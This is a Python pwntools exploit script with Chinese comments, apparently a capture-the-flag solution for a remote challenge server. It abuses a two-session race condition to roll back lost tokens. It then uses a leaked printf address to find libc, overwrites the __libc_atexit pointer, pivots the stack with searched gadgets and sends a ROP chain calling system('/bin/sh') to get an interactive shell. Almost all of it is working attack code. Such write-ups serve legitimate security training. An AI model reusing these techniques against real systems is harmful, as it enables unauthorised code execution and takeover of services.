#!/usr/bin/env python3
from pwn import *
import re
import sys

# context.log_level = 'debug' # 如果你想看收发细节可以解开
context.arch = 'amd64'
context.os = 'linux'

TARGET_TOKENS = 0x23333333

def parse_tokens(text):
    # 用正则提取当前的金币数量
    match = re.search(r'You now have (\d+)', text)
    if match:
        return int(match.group(1))
    return None

def login():
    # 建立连接并登录 kk
    io = remote('chal.thuctf.redbud.info', 33618)
    io.recvuntil(b'nickname: ')
    io.sendline(b'kk')
    io.recvuntil(b'passphrase: ')
    io.sendline(b'password123')
    out = io.recvuntil(b'> ').decode()
    return io, parse_tokens(out)

def solve():
    libc = ELF('./src/libc.so.6', checksec=False)
    
    log.info("Logging into Session A and Session B...")
    io_A, tokens_A = login()
    io_B, tokens_B = login()
    
    if tokens_A is None or tokens_B is None:
        log.error("Failed to parse tokens at login.")
        return
        
    current_tokens = max(tokens_A, tokens_B)
    log.info(f"Starting tokens: {current_tokens}")

    log.info("Starting Race Condition Token Farming...")
    rounds = 0
    
    # ================= 1. 逻辑漏洞刷钱 =================
    while current_tokens < TARGET_TOKENS:
        rounds += 1
        io_A.sendline(b'1')
        io_A.recvuntil(b'between 0 and 23:\n> ')
        io_A.sendline(b'0') # 无脑猜 0 就行，反正输了不扣钱
        
        out = io_A.recvuntil(b'> ').decode()
        new_tokens = parse_tokens(out)
        
        if new_tokens is None:
            log.warning("Something went wrong, resyncing...")
            io_A.close()
            io_A, _ = login()
            continue
            
        if new_tokens > current_tokens:
            # 猜中了！金币翻倍
            current_tokens = new_tokens
            sys.stdout.write(f"\r[+] Round {rounds}: WIN! Tokens doubled to {current_tokens}      ")
            sys.stdout.flush()
            
            if current_tokens >= TARGET_TOKENS:
                print() # 换行
                break
                
            # A 选 2 触发保存新进度，并回到菜单
            io_A.sendline(b'2')
            io_A.recvuntil(b'> ')
            
            # B 必须重新连接，才能从数据库里读取到刚刚翻倍的金币
            io_B.close()
            io_B, _ = login()
        else:
            # 猜错了！金币减半
            sys.stdout.write(f"\r[-] Round {rounds}: Loss. Restoring from B... (Tokens remain {current_tokens})")
            sys.stdout.flush()
            
            # B 选 2 触发保存，用 B 内存里旧的（多的）金币覆盖掉数据库里 A 输掉的记录
            io_B.sendline(b'2')
            io_B.recvuntil(b'> ')
            
            # A 重新连接，读取被 B 恢复的金币数量
            io_A.close()
            io_A, _ = login()

    # 如果是从 while 循环里 break 出来的，说明金币已经达标了！
    log.success(f"Reached Target Tokens! {current_tokens} >= {TARGET_TOKENS}")
    
    # ================= 2. 漏洞利用拿 Shell =================
    log.info("Triggering Option 2 to claim gift and leak libc...")
    io_A.sendline(b'2')
    
    # 接收 printf 泄露地址
    out = io_A.recvuntil(b'Lucky address:').decode()
    match = re.search(r'(0x[0-9a-f]+)', out)
    if not match:
        log.error("Failed to find printf leak. Maybe target tokens wasn't reached?")
        return
        
    printf_addr = int(match.group(1), 16)
    log.info(f"Leaked printf address: {hex(printf_addr)}")
    
    # 计算 libc 基址
    libc.address = printf_addr - 0x606f0
    log.success(f"Calculated libc base: {hex(libc.address)}")
    
    # 目标地址
    target_addr = libc.address + 0x2169f8
    log.info(f"Target '__libc_atexit' array: {hex(target_addr)}")
    
    # 发送目标地址（不带换行，模拟 Ctrl+D）
    io_A.send(str(target_addr).encode()) 
    
    io_A.recvuntil(b'Firecracker payload:')
    
    # 构建 ROP 链
    rop = ROP(libc)
    pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
    ret = rop.find_gadget(['ret'])[0]
    bin_sh = next(libc.search(b'/bin/sh\x00'))
    system = libc.sym['system']
    
    # 栈迁移的字节码 (避免 Windows 下 as 汇编器报错)
    pivot_gadgets_bytes = [
        b'\x48\x89\xdc\x5b\xc3',      # mov rsp, rbx; pop rbx; ret
        b'\x48\x89\xdc\x5d\xc3',      # mov rsp, rbx; pop rbp; ret
        b'\x48\x89\xdc\x41\x5c\xc3',  # mov rsp, rbx; pop r12; ret
        b'\x48\x87\xe3\x5b\xc3',      # xchg rsp, rbx; pop rbx; ret
        b'\x53\x5c\x5b\xc3',          # push rbx; pop rsp; pop rbx; ret
    ]
    
    pivot_gadget = None
    for bytecode in pivot_gadgets_bytes:
        try:
            pivot_gadget = next(libc.search(bytecode))
            break
        except StopIteration:
            continue
            
    if pivot_gadget:
        log.success(f"Found stack pivot gadget: {hex(pivot_gadget)}")
        # 我们的 payload 写在指针数组里，程序执行 call *(%rbx) 时，
        # rbx 刚好指向我们的 payload 开头，所以用 mov rsp, rbx 即可完美劫持栈！
        payload = flat([
            pivot_gadget,  # 1. Pivot! 把 rsp 切过来，同时消耗掉 8 字节
            pop_rdi,       # 2. 从这里开始正常的 ROP 链
            bin_sh,
            ret,           # 3. ret 用于对齐 16 字节栈 (system 函数的苛刻要求)
            system         # 4. /bin/sh
        ])
    else:
        log.error("Could not find pivot gadget!")
        return
        
    log.info("Sending final ROP payload...")
    io_A.send(payload)
    
    log.success("Exploit complete! Enjoy your shell.")
    io_A.interactive()

if __name__ == '__main__':
    solve()